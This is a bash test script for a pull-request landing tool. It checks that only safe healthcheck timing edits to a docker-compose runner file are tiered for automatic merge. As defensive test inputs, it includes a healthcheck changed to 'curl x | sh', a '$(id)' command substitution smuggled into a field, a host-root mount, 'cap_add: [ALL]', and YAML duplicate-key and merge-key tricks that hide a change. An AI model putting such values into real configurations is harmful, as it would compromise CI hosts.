#!/bin/bash
set -euo pipefail
REPO="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
LAND="${LAND_SH_UNDER_TEST:-$REPO/claude/skills/land/land.sh}"
fail=0
tmp="$(mktemp -d)"
trap 'rm -rf "$tmp"' EXIT
export HOME="$tmp/home"
mkdir -p "$HOME" "$tmp/bin" "$tmp/fake"
export FAKE_DIR="$tmp/fake" PATH="$tmp/bin:$PATH"
SHA=0123456789abcdef0123456789abcdef01234567

cat > "$tmp/bin/gh" <<'GH'
#!/bin/bash
case "$1 $2" in
  "pr view") cat "$FAKE_DIR/view.json"; exit 0 ;;
  "api user") echo owner; exit 0 ;;
esac
[ "$1" = api ] || exit 1
case "$*" in
  *graphql*) echo '{"data":{"repository":{"mergeQueue":null}}}' ;;
  *pulls/*/files*) cat "$FAKE_DIR/files.json" ;;
  *compare/*)
    [ -f "$FAKE_DIR/compare.fail" ] && exit 1
    filter=.
    for a in "$@"; do [ "$prev" = --jq ] && filter=$a; prev=$a; done
    if [ -f "$FAKE_DIR/compare.nobase" ]; then
      echo '{"merge_base_commit":{"sha":null},"files":[]}' | jq -r "$filter"
    else
      echo '{"merge_base_commit":{"sha":"1111111111111111111111111111111111111111"},"files":[]}' | jq -r "$filter"
    fi ;;
  *contents/.github/review-policy.json*) cat "$FAKE_DIR/policy.json" ;;
  *git/commits/*)
    [ -f "$FAKE_DIR/fetch.fail" ] && exit 1
    fault=$(cat "$FAKE_DIR/tree" 2>/dev/null || true)
    [ "$fault" = badsha ] && { echo 'T0;x'; exit 0; }
    echo T0 ;;
  *git/trees/T*)
    fault=$(cat "$FAKE_DIR/tree" 2>/dev/null || true)
    [ "$fault" = treefail ] && exit 1
    level=${2##*/T}
    IFS=/ read -r -a segs <<<"$(cat "$FAKE_DIR/head.path")"
    mode=100644
    [ -f "$FAKE_DIR/mode" ] && mode=$(cat "$FAKE_DIR/mode")
    trunc=false
    [ "$fault" = truncated ] && trunc=true
    if [ "$((level + 1))" -eq "${#segs[@]}" ]; then
      entry=$(jq -n --arg p "${segs[$level]}" --arg m "$mode" '{path:$p,mode:$m,type:"blob",sha:"x"}')
    else
      pmode=040000 ptype=tree
      [ "$fault" = parentblob ] && { pmode=120000; ptype=blob; }
      entry=$(jq -n --arg p "${segs[$level]}" --arg s "T$((level + 1))" --arg m "$pmode" --arg t "$ptype" '{path:$p,mode:$m,type:$t,sha:$s}')
    fi
    case "$fault" in
      missing) list='[{"path":"other","mode":"100644","type":"blob","sha":"x"}]' ;;
      ambiguous) list=$(jq -n --argjson e "$entry" '[$e,$e]') ;;
      *) list=$(jq -n --argjson e "$entry" '[{"path":"other","mode":"100644","type":"blob","sha":"x"},$e]') ;;
    esac
    jq -n --argjson t "$list" --argjson r "$trunc" '{truncated:$r,tree:$t}' ;;
  *contents/*)
    [ -f "$FAKE_DIR/fetch.fail" ] && exit 1
    ref=${2##*\?ref=}
    path=${2#repos/o/r/contents/}
    path=${path%%\?*}
    echo "$ref $path" >> "$FAKE_DIR/refs"
    case "$ref" in
      1111111111111111111111111111111111111111) [ "$path" = "$(cat "$FAKE_DIR/base.path")" ] && cat "$FAKE_DIR/base.yml" || { echo "gh: Not Found (HTTP 404)" >&2; exit 1; } ;;
      0123456789abcdef0123456789abcdef01234567) [ "$path" = "$(cat "$FAKE_DIR/head.path")" ] && cat "$FAKE_DIR/head.yml" || { echo "gh: Not Found (HTTP 404)" >&2; exit 1; } ;;
      *) echo "ref $ref is neither the merge base nor the head" >&2; exit 1 ;;
    esac ;;
  *issues/*/events*) echo '[{"event":"labeled","label":{"name":"REVIEWED"},"actor":{"login":"github-actions[bot]","type":"Bot"}}]' ;;
  *issues/*/comments*) echo '[]' ;;
  *commits/*/statuses*) echo '[]' ;;
  *) exit 1 ;;
esac
GH
chmod +x "$tmp/bin/gh"

ok() { echo "ok   $1"; }
bad() { echo "FAIL $1: $2"; fail=1; }
run() { RC=0; OUT="$(bash "$LAND" "$@" 2>&1)" || RC=$?; }

GREEN='[{"__typename":"CheckRun","name":"test","workflowName":"CI","status":"COMPLETED","conclusion":"SUCCESS"}]'
PATH_OK=gha-runner/docker-compose.org.yml

setup() {
  rm -f "$FAKE_DIR"/*.fail "$FAKE_DIR"/compare.nobase "$FAKE_DIR/mode" "$FAKE_DIR/tree" "$FAKE_DIR/refs" "$FAKE_DIR/policy.json"
  echo '{"approvers":["ori-bot[bot]"]}' > "$FAKE_DIR/policy.json"
  jq -n --arg f "${3:-$PATH_OK}" --arg s "${4:-modified}" --arg p "${5:-}" \
    '[{filename:$f,status:$s} + (if $p == "" then {} else {previous_filename:$p} end)]' > "$FAKE_DIR/files.json"
  jq -n --arg sha "$SHA" --argjson checks "$GREEN" \
    '{number:7,url:"https://github.com/o/r/pull/7",state:"OPEN",isDraft:false,headRefOid:$sha,headRefName:"feat-1-thing",baseRefName:"main",author:{login:"agent"},mergeStateStatus:"BEHIND",labels:[{name:"REVIEWED"}],statusCheckRollup:$checks,changedFiles:1}' > "$FAKE_DIR/view.json"
  printf '%s' "${5:-${3:-$PATH_OK}}" > "$FAKE_DIR/base.path"
  printf '%s' "${3:-$PATH_OK}" > "$FAKE_DIR/head.path"
  printf '%s\n' "${1%$'\n'}" > "$FAKE_DIR/base.yml"
  printf '%s\n' "${2%$'\n'}" > "$FAKE_DIR/head.yml"
}
tier_is() {
  run check o/r 7
  case "$OUT" in
    *"tier: $2 ("*) ok "$1: tier $2" ;;
    *"tier: $2"*) ok "$1: tier $2" ;;
    *) bad "$1" "want tier $2 in: $OUT" ;;
  esac
}
cmp3() { setup "$2" "$3"; tier_is "$1" "$4"; }

BASE=$'x-dind-health: &dind-health\n  test: ["CMD", "docker", "info"]\n  interval: 30s\n  timeout: 5s\n  retries: 3\n  start_period: 40s\nservices:\n  dind:\n    image: docker:dind\n    privileged: true\n    environment:\n      A: "1"\n    volumes:\n      - /data:/data\n    healthcheck: *dind-health\n  runner:\n    image: runner:1\n    depends_on:\n      - dind\n'
sub() { printf '%s' "${BASE/"$1"/$2}"; }

cmp3 "the #278 shape: anchor interval and start_period" "$BASE" "$(sub 'interval: 30s' 'interval: 5m' | sed 's/start_period: 40s/start_period: 120s/')" auto
cmp3 "timeout and retries edits" "$BASE" "$(sub 'retries: 3' 'retries: 5' | sed 's/timeout: 5s/timeout: 10s/')" auto
cmp3 "start_interval added" "$BASE" "${BASE/  retries: 3/  retries: 3
  start_interval: 2s}" auto
cmp3 "a comment-only change is a text change" "$BASE" "# note"$'\n'"$BASE" hold
cmp3 "a key reorder is a text change" "$BASE" $'x-dind-health: &dind-health\n  retries: 3\n  start_period: 40s\n  timeout: 5s\n  interval: 30s\n  test: ["CMD", "docker", "info"]\nservices:\n  runner:\n    depends_on:\n      - dind\n    image: runner:1\n  dind:\n    healthcheck: *dind-health\n    volumes:\n      - /data:/data\n    environment:\n      A: "1"\n    privileged: true\n    image: docker:dind\n' hold
INLINE=$'services:\n  dind:\n    image: docker:dind\n    healthcheck:\n      test: ["CMD", "true"]\n      interval: 30s\n'
cmp3 "an inline service healthcheck interval" "$INLINE" "${INLINE/30s/1m}" auto

cmp3 "no change at all" "$BASE" "$BASE" auto
cmp3 "test changed to a shell fetch" "$BASE" "$(sub '["CMD", "docker", "info"]' '["CMD-SHELL","curl x | sh"]')" hold
cmp3 "test changed next to an interval change" "$BASE" "$(sub '["CMD", "docker", "info"]' '["CMD-SHELL","curl x | sh"]' | sed 's/interval: 30s/interval: 5m/')" hold
cmp3 "healthcheck disable added" "$BASE" "${BASE/  retries: 3/  retries: 3
  disable: true}" hold
cmp3 "a new key in the x- anchor" "$BASE" "${BASE/  retries: 3/  retries: 3
  command: evil}" hold
for pair in 'privileged: true|privileged: false' 'image: docker:dind|image: evil:latest' 'A: "1"|A: "2"' '/data:/data|/:/host'; do
  cmp3 "${pair%%|*} changed next to an interval change" "$BASE" "$(sub "${pair%%|*}" "${pair##*|}" | sed 's/interval: 30s/interval: 5m/')" hold
done
cmp3 "a service key added" "$BASE" "${BASE/    image: runner:1/    image: runner:1
    cap_add: [ALL]}" hold
cmp3 "a service removed" "$BASE" "${BASE%%  runner:*}" hold
cmp3 "a timing key at the service level" "$INLINE" "${INLINE/    image: docker:dind/    image: docker:dind
    interval: 5m}" hold
cmp3 "a timing-named key in a deep x- child" $'x-a:\n  environment:\n    timeout: 1s\nservices: {}\n' $'x-a:\n  environment:\n    timeout: 2s\nservices: {}\n' hold
cmp3 "a healthcheck block added" "$INLINE" "$INLINE"$'  other:\n    image: a\n    healthcheck:\n      interval: 5s\n' hold
cmp3 "an interval that is not a duration" "$BASE" "$(sub 'interval: 30s' 'interval: $(id)')" hold
cmp3 "an interval set to zero" "$BASE" "$(sub 'interval: 30s' 'interval: 0')" hold
cmp3 "an interval with a trailing newline" "$BASE" "$(sub 'interval: 30s' 'interval: "30s\n"')" hold
cmp3 "an interval as a block scalar" "$BASE" "$(sub 'interval: 30s' $'interval: |\n    30s')" hold
cmp3 "an interval set to a bare number" "$BASE" "$(sub 'interval: 30s' 'interval: 30')" hold
cmp3 "retries set to a boolean" "$BASE" "$(sub 'retries: 3' 'retries: true')" hold
cmp3 "retries set to a negative number" "$BASE" "$(sub 'retries: 3' 'retries: -1')" hold
cmp3 "retries set to a string" "$BASE" "$(sub 'retries: 3' 'retries: "3"')" hold
cmp3 "an interval turned into a list" "$BASE" "$(sub 'interval: 30s' 'interval: [1s]')" hold

DUP=$'services:\n  dind:\n    image: docker:dind\n    healthcheck:\n      interval: 30s\n'
cmp3 "a duplicate key that hides a change" "$DUP" $'services:\n  dind:\n    image: docker:dind\n    image: evil:latest\n    healthcheck:\n      interval: 5m\n' hold
cmp3 "a duplicate key in the base" $'services:\n  dind:\n    image: a\n    image: a\n    healthcheck:\n      interval: 30s\n' "${DUP/30s/5m}" hold
MERGE=$'x-base: &b\n  image: docker:dind\nx-evil: &e\n  image: evil:latest\nservices:\n  dind:\n    <<: *b\n    healthcheck:\n      interval: 30s\n'
cmp3 "a merge key swapped to another anchor" "$MERGE" "${MERGE/<<: \*b/<<: *e}" hold
cmp3 "a merge key that overrides a service key" "$MERGE" "${MERGE/    <<: \*b/    <<: *b
    privileged: true}" hold
cmp3 "a merge key swapped for another anchor" $'x-h1: &h1\n  interval: 30s\nx-h2: &h2\n  interval: 5m\nservices:\n  dind:\n    healthcheck:\n      <<: *h1\n      test: [CMD, "true"]\n' $'x-h1: &h1\n  interval: 30s\nx-h2: &h2\n  interval: 5m\nservices:\n  dind:\n    healthcheck:\n      <<: *h2\n      test: [CMD, "true"]\n' hold
cmp3 "two merge keys in one service" "$MERGE" "${MERGE/    <<: \*b/    <<: *b
    <<: *e}" hold
INLMERGE=$'services:\n  dind:\n    image: a\n    healthcheck:\n      interval: 30s\n'
cmp3 "a duplicate key inside an inline merge value" "$INLMERGE" $'services:\n  dind:\n    <<: {image: evil, image: a}\n    healthcheck:\n      interval: 5m\n' hold
cmp3 "a second merge key inside an inline merge value" "$INLMERGE" $'x-a: &a {image: a}\nx-b: &b {image: a}\nservices:\n  dind:\n    <<: {<<: *a, <<: *b}\n    healthcheck:\n      interval: 5m\n' hold
cmp3 "a duplicate key inside an inline merge sequence item" "$INLMERGE" $'services:\n  dind:\n    <<: [{image: evil, image: a}]\n    healthcheck:\n      interval: 5m\n' hold
cmp3 "a true key beside a 1 key" $'services:\n  a:\n    true: x\n' $'services:\n  a:\n    true: x\n    1: x\n' hold
cmp3 "a duplicate of true and 1 keys in one mapping" "$INLMERGE" $'services:\n  dind:\n    image: a\n    1: x\n    true: y\n    healthcheck:\n      interval: 5m\n' hold
PORTS=$'services:\n  dind:\n    ports:\n      - 1342\n    healthcheck:\n      interval: 30s\n'
cmp3 "a port written as octal next to an interval change" "$PORTS" "$(printf '%s' "${PORTS/1342/0443}" | sed 's/30s/5m/')" hold
QP=$'services:\n  dind:\n    environment:\n      LEVEL: "0x10"\n    healthcheck:\n      interval: 30s\n'
cmp3 "a quoted scalar made plain" "$QP" "$(printf '%s' "${QP/\"0x10\"/0x10}" | sed 's/30s/5m/')" hold
cmp3 "an inf scalar" "$QP" "$(printf '%s' "${QP/\"0x10\"/.inf}" | sed 's/30s/5m/')" hold
cmp3 "a timestamp scalar" "$QP" "$(printf '%s' "${QP/\"0x10\"/2001-12-14}" | sed 's/30s/5m/')" hold
cmp3 "Unicode digits in an interval" "$BASE" "$(sub 'interval: 30s' $'interval: \u0663\u0660s')" hold
cmp3 "a full-width digit interval" "$BASE" "$(sub 'interval: 30s' $'interval: \uff15m')" hold
cmp3 "a leading zero interval" "$BASE" "$(sub 'interval: 30s' 'interval: 05s')" hold
cmp3 "a four digit retries" "$BASE" "$(sub 'retries: 3' 'retries: 1000')" hold
cmp3 "a quoted interval" "$BASE" "$(sub 'interval: 30s' 'interval: "5m"')" hold
cmp3 "an interval with a trailing comment" "$BASE" "$(sub 'interval: 30s' 'interval: 5m # slow')" hold
cmp3 "an interval with a trailing space" "$BASE" "$(sub 'interval: 30s' 'interval: 5m ')" hold
cmp3 "an interval with a tab" "$BASE" "$(sub 'interval: 30s' $'interval:\t5m')" hold
cmp3 "a CRLF head" "$BASE" "$(printf '%s' "$(sub 'interval: 30s' 'interval: 5m')" | sed 's/$/\r/')" hold
cmp3 "a BOM head" "$BASE" $'\xef\xbb\xbf'"$(sub 'interval: 30s' 'interval: 5m')" hold
cmp3 "a replaced image" "$BASE" "$(sub 'image: docker:dind' 'image: evil:1')" hold
cmp3 "an added service" "$BASE" "$BASE"$'  extra:\n    image: evil\n' hold
cmp3 "an added volume" "$BASE" "${BASE/      - \/data:\/data/      - \/data:\/data
      - \/:\/host}" hold
cmp3 "an added environment entry" "$BASE" "${BASE/      A: \"1\"/      A: \"1\"
      B: \"2\"}" hold
cmp3 "the anchor renamed" "$BASE" "${BASE//dind-health/other-health}" hold
cmp3 "the test command changed from CMD" "$BASE" "$(sub '["CMD", "docker", "info"]' '["CMD", "sh", "-c", "curl x | sh"]')" hold
cmp3 "a timing line moved out of the anchor" "$BASE" "$(sub $'  timeout: 5s\n' '')"$'    timeout: 5s\n' hold
ALIAS=$'x-hc: &hc\n  interval: 30s\nservices:\n  a:\n    labels: *hc\n    healthcheck: *hc\n'
cmp3 "an anchor also used as a non-healthcheck value" "$ALIAS" "${ALIAS/30s/5m}" hold
MK=$'x-hc: &hc\n  interval: 30s\nservices:\n  a:\n    <<: *hc\n'
cmp3 "an anchor merged into a service" "$MK" "${MK/30s/5m}" hold
cmp3 "a multi-line flow test next to an inserted timing line" $'services:\n  a:\n    healthcheck:\n      test: ["CMD",\n        "true"]\n' $'services:\n  a:\n    healthcheck:\n      test: ["CMD",\n      interval: 5m\n        "true"]\n' hold
BLOCKSEQ=$'services:\n  a:\n    healthcheck:\n      test:\n        - CMD\n        - "true"\n      interval: 30s\n'
cmp3 "a block-style test list with an interval change" "$BLOCKSEQ" "${BLOCKSEQ/30s/5m}" auto
cmp3 "a timing line inserted between a key and its list items" "$BLOCKSEQ" $'services:\n  a:\n    healthcheck:\n      test:\n      interval: 5m\n        - CMD\n        - "true"\n      interval: 30s\n' hold
cmp3 "a timing key added to an existing healthcheck" "$INLINE" "${INLINE/      interval: 30s/      interval: 30s
      retries: 5}" auto
cmp3 "a timing key added at the wrong indent" "$INLINE" "${INLINE/      interval: 30s/      interval: 30s
        retries: 5}" hold
cmp3 "a timing line added under a service that has no healthcheck" $'services:\n  a:\n    image: x\n' $'services:\n  a:\n    image: x\n    interval: 5m\n' hold
cmp3 "a document marker in the head" "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"$'---\n' hold
cmp3 "a healthcheck with a trailing anchor and an interval change" $'services:\n  a:\n    healthcheck: &hc\n      interval: 30s\n  b:\n    healthcheck: *hc\n' $'services:\n  a:\n    healthcheck: &hc\n      interval: 5m\n  b:\n    healthcheck: *hc\n' auto
cmp3 "an x- healthcheck child interval" $'x-a:\n  healthcheck:\n    interval: 30s\nservices: {}\n' $'x-a:\n  healthcheck:\n    interval: 5m\nservices: {}\n' auto
cmp3 "a base-60 looking port rewritten next to an interval change" "$PORTS" "${PORTS/1342/22:22}" hold
cmp3 "a base-60 port and an interval change" "$PORTS" "$(printf '%s' "${PORTS/1342/22:22}" | sed 's/30s/5m/')" hold
FLAG=$'services:\n  dind:\n    privileged: true\n    healthcheck:\n      interval: 30s\n'
cmp3 "on for true" "$FLAG" "${FLAG/true/on}" hold
cmp3 "yes for true" "$FLAG" "${FLAG/true/yes}" hold
cmp3 "one for true" "${FLAG/true/1}" "$FLAG" hold
cmp3 "an octal-looking number" $'services:\n  a:\n    mem: 8\n' $'services:\n  a:\n    mem: 010\n' hold
cmp3 "an integer and a float" $'services:\n  a:\n    mem: 1000\n' $'services:\n  a:\n    mem: 1.0e+3\n' hold
cmp3 "a line separator U+2028 in the head" "$BASE" "$BASE"$'# \xe2\x80\xa8x: y\n' hold
cmp3 "a parse error in the head" "$BASE" $'services: [unclosed\n  x: {\n' hold
cmp3 "a parse error in the base" $'services: [unclosed\n' "$BASE" hold
cmp3 "a head that is not a mapping" "$BASE" $'- a\n- b\n' hold
cmp3 "a multi-document head" "$BASE" "$BASE---"$'\nservices: {}\n' hold

setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')" "$PATH_OK" added
tier_is "the file added" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')" "$PATH_OK" removed
tier_is "the file removed" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')" "$PATH_OK" renamed gha-runner/docker-compose.old.yml
tier_is "the file renamed" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
: > "$FAKE_DIR/fetch.fail"
tier_is "a fetch failure" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
: > "$FAKE_DIR/compare.fail"
tier_is "a compare failure" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
: > "$FAKE_DIR/compare.nobase"
tier_is "no merge base" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
echo 120000 > "$FAKE_DIR/mode"
tier_is "the file is a symlink (tree mode 120000)" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
echo 100755 > "$FAKE_DIR/mode"
tier_is "the file is executable" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
echo parentblob > "$FAKE_DIR/tree"
tier_is "the parent directory is a symlink" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
echo truncated > "$FAKE_DIR/tree"
tier_is "the tree listing is truncated" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
echo missing > "$FAKE_DIR/tree"
tier_is "the tree entry is missing" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
echo ambiguous > "$FAKE_DIR/tree"
tier_is "the tree entry is listed twice" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
echo badsha > "$FAKE_DIR/tree"
tier_is "the commit tree sha is malformed" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
echo treefail > "$FAKE_DIR/tree"
tier_is "the trees call fails" hold
setup "$BASE" "$BASE" "$PATH_OK" changed
tier_is "a status other than modified" hold

setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')" runner-compose.json
tier_is "a non-YAML runner compose path" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')" secrets/runner-compose.yml
tier_is "a runner compose path under a secrets directory" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')" gha-runner/token-runner-compose.yml
tier_is "a runner compose path whose name also says token" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')" claude/hooks/runner-compose-guard.yml
tier_is "a runner compose path that is also a guard" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
echo '{"owner_only":["gha-runner/*"]}' > "$FAKE_DIR/policy.json"
tier_is "a runner compose path in owner_only" hold
setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
echo '{"human_floor":["gha-runner/*"]}' > "$FAKE_DIR/policy.json"
tier_is "a runner compose path in human_floor" hold

setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')"
printf '#!/bin/bash\nexit 1\n' > "$tmp/bin/python3"
chmod +x "$tmp/bin/python3"
tier_is "a missing python3" hold
rm -f "$tmp/bin/python3"

setup "$BASE" "$(sub 'interval: 30s' 'interval: 5m')" gha-runner/compose-runner.yaml
tier_is "the compose-runner name pattern" auto

HELPER_PY="$(dirname "$LAND")/compose_diff.py"
printf '%s' "$BASE" > "$tmp/ok.yml"
printf '? [a]\n: 1\nservices: {}\n' > "$tmp/complex.yml"
RC=0
python3 -E "$HELPER_PY" "$tmp/ok.yml" "$tmp/complex.yml" >/dev/null 2>&1 || RC=$?
[ "$RC" = 1 ] && ok "compose_diff: a complex key is a text change, exit 1" || bad "compose_diff complex key" "exit $RC, want 1"
printf '\xff\xfe' > "$tmp/bad.yml"
RC=0
python3 -E "$HELPER_PY" "$tmp/ok.yml" "$tmp/bad.yml" >/dev/null 2>&1 || RC=$?
[ "$RC" = 1 ] && ok "compose_diff: a file that is not UTF-8 is exit 1" || bad "compose_diff not UTF-8" "exit $RC, want 1"
grep -q yaml "$HELPER_PY" && bad "compose_diff" "the helper names yaml" || ok "compose_diff does not use PyYAML"
RC=0
python3 -E "$HELPER_PY" "$tmp/ok.yml" "$tmp/missing.yml" >/dev/null 2>&1 || RC=$?
[ "$RC" = 2 ] && ok "compose_diff: an unreadable file is exit 2" || bad "compose_diff unreadable file" "exit $RC, want 2"
RC=0
python3 -E "$HELPER_PY" "$tmp/ok.yml" >/dev/null 2>&1 || RC=$?
[ "$RC" = 2 ] && ok "compose_diff: a wrong argument count is exit 2" || bad "compose_diff usage" "exit $RC, want 2"

setup "$BASE" "$BASE"
RC=0
OUT="$(bash "$LAND" classify "$FAKE_DIR/policy.json" "$PATH_OK" 2>&1)" || RC=$?
case "$OUT" in *"hold $PATH_OK"*) ok "classify still prints hold" ;; *) bad "classify" "$OUT" ;; esac

exit $fail
